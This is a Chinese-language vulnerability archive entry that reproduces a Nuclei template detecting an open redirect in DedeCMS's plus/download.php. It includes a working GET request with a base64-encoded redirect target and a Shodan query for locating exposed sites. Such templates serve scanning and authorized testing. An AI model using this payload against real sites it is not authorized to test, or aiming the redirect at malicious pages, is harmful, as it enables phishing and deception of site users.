---
title: 'dedecms-openredirect: DedeCMS - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: dedecms
product: DedeCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dedecms/dedecms-openredirect.yaml
biupoc_url: https://poc.biu.life/ti/syhNVkQkaDw9RoGWROHJfDnHIIbDPFZKu05SDNeLd10eZGFAwAdTKaLVtlsQQd5XyinzYa12DnjwRMVLQg
references:
- https://nvd.nist.gov/vuln/detail/CVE-2024-57241
- https://github.com/woshidaheike/dedecms-url-redirection
- https://pentest-tools.com/vulnerabilities-exploits/dedecms-open-redirect-via-downloadphp_29089
- https://github.com/advisories/GHSA-6vpc-jmr8-rh6f
- https://s4e.io/tools/dedecms-open-redirect-via-downloadphp-cve-2024-57241
---

# dedecms-openredirect: DedeCMS - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/syhNVkQkaDw9RoGWROHJfDnHIIbDPFZKu05SDNeLd10eZGFAwAdTKaLVtlsQQd5XyinzYa12DnjwRMVLQg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：DedeCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DedeCMS contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: dedecms-openredirect

info:
  name: DedeCMS - Open Redirect
  author: pikpikcu
  severity: medium
  description: DedeCMS contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://blog.csdn.net/ystyaoshengting/article/details/82734888
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
    cpe: cpe:2.3:a:dedecms:dedecms:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"power by dedecms" || title:"dedecms"
    product: dedecms
    vendor: dedecms
  tags: dedecms,redirect,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/plus/download.php?open=1&link=aHR0cHM6Ly9pbnRlcmFjdC5zaA=="

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Location: https://interact.sh"
        part: header

      - type: status
        status:
          - 302
# digest: 4a0a004730450221009f0e02299ccd14e63151388594d3427c28c945f98371081a2a57aa93144ef73702206642041203de22d7e7d64a21f68e2876f9157babdf6805d5368d8da0b60f4353:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dedecms-openredirect-dedecms-open-redirect.yaml`](../../pocs/2025/2025_dedecms-openredirect-dedecms-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dedecms/dedecms-openredirect.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2024-57241
- https://github.com/woshidaheike/dedecms-url-redirection
- https://pentest-tools.com/vulnerabilities-exploits/dedecms-open-redirect-via-downloadphp_29089
- https://github.com/advisories/GHSA-6vpc-jmr8-rh6f
- https://s4e.io/tools/dedecms-open-redirect-via-downloadphp-cve-2024-57241
